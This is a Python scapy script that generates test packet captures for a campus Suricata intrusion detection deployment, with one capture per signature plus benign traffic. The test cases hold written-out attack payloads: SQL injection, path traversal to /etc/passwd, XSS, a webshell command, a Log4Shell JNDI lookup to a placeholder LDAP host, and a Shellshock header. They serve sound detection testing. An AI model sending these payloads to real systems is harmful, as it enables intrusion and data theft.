"""Builds one packet capture per campus signature, each containing traffic
that the signature must detect. deploy/verify-rules.sh replays them through
Suricata on the sensor and checks every expected SID fires.

    pip install scapy
    python tools/make_test_pcaps.py tests/pcaps

Addresses match suricata/campusguard-nids.yaml: 192.0.2.10 is a $WEB_SERVERS host,
10.10.20.50 the LMS, 203.0.113.0/24 / 198.51.100.0/24 play the Internet."""

import os
import sys

from scapy.all import DNS, DNSQR, ICMP, IP, TCP, UDP, Raw, wrpcap

ATTACKER, ATTACKER2 = "203.0.113.66", "198.51.100.77"
WEB, LMS, DNS_SRV = "192.0.2.10", "10.10.20.50", "10.10.1.53"
STUDENT, STAFF, ADMIN = "10.60.3.21", "10.20.8.14", "10.40.1.20"


def tcp_session(client, server, sport, dport, request, response=b"", t0=1.0):
    """Handshake, one request, one response, clean close - what Suricata needs
    to reassemble the stream and run the application-layer parsers."""
    c_seq, s_seq = 1000, 5000
    pkts = [
        IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="S", seq=c_seq),
        IP(src=server, dst=client) / TCP(sport=dport, dport=sport, flags="SA", seq=s_seq, ack=c_seq + 1),
        IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="A", seq=c_seq + 1, ack=s_seq + 1),
        IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="PA", seq=c_seq + 1, ack=s_seq + 1) / Raw(request),
        IP(src=server, dst=client) / TCP(sport=dport, dport=sport, flags="A", seq=s_seq + 1, ack=c_seq + 1 + len(request)),
    ]
    c_next, s_next = c_seq + 1 + len(request), s_seq + 1
    if response:
        pkts += [
            IP(src=server, dst=client) / TCP(sport=dport, dport=sport, flags="PA", seq=s_next, ack=c_next) / Raw(response),
            IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="A", seq=c_next, ack=s_next + len(response)),
        ]
        s_next += len(response)
    pkts += [
        IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="FA", seq=c_next, ack=s_next),
        IP(src=server, dst=client) / TCP(sport=dport, dport=sport, flags="FA", seq=s_next, ack=c_next + 1),
        IP(src=client, dst=server) / TCP(sport=sport, dport=dport, flags="A", seq=c_next + 1, ack=s_next + 1),
    ]
    for i, p in enumerate(pkts):
        p.time = t0 + i * 0.001
    return pkts


def http_get(client, server, path, host="portal.campus.example", ua="Mozilla/5.0", extra_headers="", sport=40001, t0=1.0):
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\n{extra_headers}"
           f"Accept: */*\r\n\r\n").encode()
    resp = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 2\r\n\r\nok"
    return tcp_session(client, server, sport, 80, req, resp, t0)


def http_post(client, server, path, body, host="portal.campus.example", sport=40002, t0=1.0):
    req = (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\n"
           f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n{body}").encode()
    resp = b"HTTP/1.1 303 See Other\r\nLocation: /\r\nContent-Length: 0\r\n\r\n"
    return tcp_session(client, server, sport, 80, req, resp, t0)


def syns(src, dst, dport, count, t0=1.0):
    pkts = []
    for i in range(count):
        p = IP(src=src, dst=dst) / TCP(sport=50000 + i, dport=dport, flags="S", seq=100 + i)
        p.time = t0 + i * 0.5
        pkts.append(p)
    return pkts


def dns_query(client, name, t0=1.0):
    p = IP(src=client, dst=DNS_SRV) / UDP(sport=53001, dport=53) / DNS(id=0x1234, rd=1, qd=DNSQR(qname=name))
    p.time = t0
    return [p]


def tls_client_hello(client, server, sni):
    """Minimal TLS 1.2 ClientHello carrying an SNI extension."""
    name = sni.encode()
    sni_ext = (b"\x00\x00" + (len(name) + 5).to_bytes(2, "big") + (len(name) + 3).to_bytes(2, "big")
               + b"\x00" + len(name).to_bytes(2, "big") + name)
    exts = sni_ext
    body = (b"\x03\x03" + bytes(32) + b"\x00" + b"\x00\x02\xc0\x2f" + b"\x01\x00"
            + len(exts).to_bytes(2, "big") + exts)
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    record = b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs
    return tcp_session(client, server, 51515, 443, record)


def exe_download(client, server):
    exe = b"MZ\x90\x00" + bytes(60) + b"This program cannot be run in DOS mode.\r\r\n$" + bytes(200)
    req = b"GET /setup.exe HTTP/1.1\r\nHost: files.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: "
            + str(len(exe)).encode() + b"\r\n\r\n" + exe)
    return tcp_session(client, server, 41000, 80, req, resp)


def benign_traffic():
    """Ordinary campus activity. No campus signature may fire on any of it."""
    pkts = []
    pkts += http_get(STUDENT, WEB, "/results.php?matric=CSC%2F2021%2F014", sport=46001, t0=1.0)
    pkts += http_get(STAFF, WEB, "/news/2026/convocation-select-committee-union-meeting", sport=46002, t0=2.0)
    pkts += http_get(STUDENT, "198.51.100.20", "/search?q=how+to+select+a+union+type+in+C", host="docs.example", sport=46003, t0=3.0)
    pkts += http_post(STUDENT, LMS, "/login/index.php", "username=csc2021014&password=Secret123",
                      host="elearning.campus.example", sport=46004, t0=4.0)
    pkts += http_get(STUDENT, LMS, "/course/view.php?id=42", host="elearning.campus.example", sport=46005, t0=5.0)
    pkts += dns_query(STUDENT, "elearning.campus.example", t0=6.0)
    pkts += dns_query(STAFF, "www.google.com", t0=6.1)
    pkts += tls_client_hello(STUDENT, "198.51.100.30", "outlook.office365.com")
    pkts += syns(STAFF, WEB, 22, 2, t0=8.0)                     # an admin's normal SSH login
    pkts += [IP(src=STAFF, dst=DNS_SRV) / ICMP(type=8, id=9, seq=i) for i in range(4)]  # ping 4 times
    return pkts


CASES = {
    "0000000_benign_traffic": benign_traffic(),
    "1000001_ssh_bruteforce": syns(ATTACKER, WEB, 22, 12),
    "1000002_rdp_bruteforce": syns(ATTACKER, "10.40.2.15", 3389, 16),
    "1000003_xmas_scan": [IP(src=ATTACKER, dst=LMS) / TCP(sport=40404, dport=80, flags="FPU")],
    "1000004_null_scan": [IP(src=ATTACKER, dst=LMS) / TCP(sport=40405, dport=80, flags=0)],
    "1000005_ping_sweep": [IP(src=STUDENT, dst=f"10.10.1.{i}") / ICMP(type=8, id=7, seq=i) for i in range(1, 40)],
    "1000010_sqli_union": http_get(ATTACKER, WEB, "/results.php?matric=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"),
    "1000011_sqli_tautology": http_get(ATTACKER, WEB, "/login.php?user=admin%27%20or%20%271%27=%271"),
    "1000012_dir_traversal": http_get(ATTACKER, WEB, "/download.php?file=../../../../etc/passwd"),
    "1000013_xss": http_get(ATTACKER, WEB, "/search?q=%3Cscript%3Ealert(1)%3C/script%3E"),
    "1000014_lms_stuffing": [p for i in range(22) for p in
                             http_post(ATTACKER2, LMS, "/login/index.php", f"username=s{i}&password=Password1",
                                       host="elearning.campus.example", sport=42000 + i, t0=1.0 + i)],
    "1000015_scanner_ua": http_get(ATTACKER, WEB, "/", ua="sqlmap/1.8.2#stable (https://sqlmap.org)"),
    "1000016_webshell": http_get(ATTACKER, WEB, "/uploads/img.php?cmd=whoami"),
    "1000020_log4j": http_get(ATTACKER, LMS, "/?x=${jndi:ldap://203.0.113.99:1389/a}", host="elearning.campus.example"),
    "1000021_shellshock": http_get(ATTACKER, WEB, "/cgi-bin/status", extra_headers="Referer: () { :; }; /bin/id\r\n"),
    "1000030_phish_dns": dns_query(STAFF, "univ-sso-login.example"),
    "1000031_phish_tls": tls_client_hello(STUDENT, "198.51.100.153", "portal-univ-verify.example"),
    "1000032_exe_download": exe_download(STUDENT, "198.51.100.40"),
    "1000033_onion_dns": dns_query(STUDENT, "exampleonionaddressxyz.onion"),
    "1000040_bittorrent": tcp_session(STUDENT, "198.51.100.88", 51413, 6881,
                                      b"\x13BitTorrent protocol" + bytes(8) + bytes(40)),
    "1000041_stratum": tcp_session("10.50.2.9", "203.0.113.27", 45000, 3333,
                                   b'{"id":1,"method":"mining.subscribe","params":["xmrig/6.21"]}\n'),
    "1000042_inbound_smb": syns(ATTACKER, "10.10.5.40", 445, 1),
    "1000043_ftp_cleartext": tcp_session(STAFF, ADMIN, 43000, 21, b"PASS Summer2026!\r\n",
                                         b"230 Login successful.\r\n"),
    "1000044_http_password": http_post(STUDENT, "198.51.100.34", "/login", "user=jdoe&password=hunter22",
                                       host="old-hostel-portal.example"),
    "1000045_inbound_telnet": syns(ATTACKER, "10.20.4.4", 23, 1),
}


def main(out_dir, base_time=0.0):
    """base_time shifts every packet (e.g. to 'now') so a demo replay shows
    up in the dashboard's recent-time views; the shipped test files use 0."""
    os.makedirs(out_dir, exist_ok=True)
    for n, (name, pkts) in enumerate(CASES.items()):
        for i, p in enumerate(pkts):
            if not getattr(p, "time", None) or p.time < 1:
                p.time = 1.0 + i * 0.01
        shifted = [p.copy() for p in pkts]
        for orig, p in zip(pkts, shifted):
            p.time = float(orig.time) + base_time + n * 60
        wrpcap(os.path.join(out_dir, name + ".pcap"), shifted)
    print(f"wrote {len(CASES)} capture files to {out_dir}")


if __name__ == "__main__":
    import time
    args = [a for a in sys.argv[1:] if a != "--now"]
    main(args[0] if args else "tests/pcaps", time.time() - 3600 if "--now" in sys.argv else 0.0)
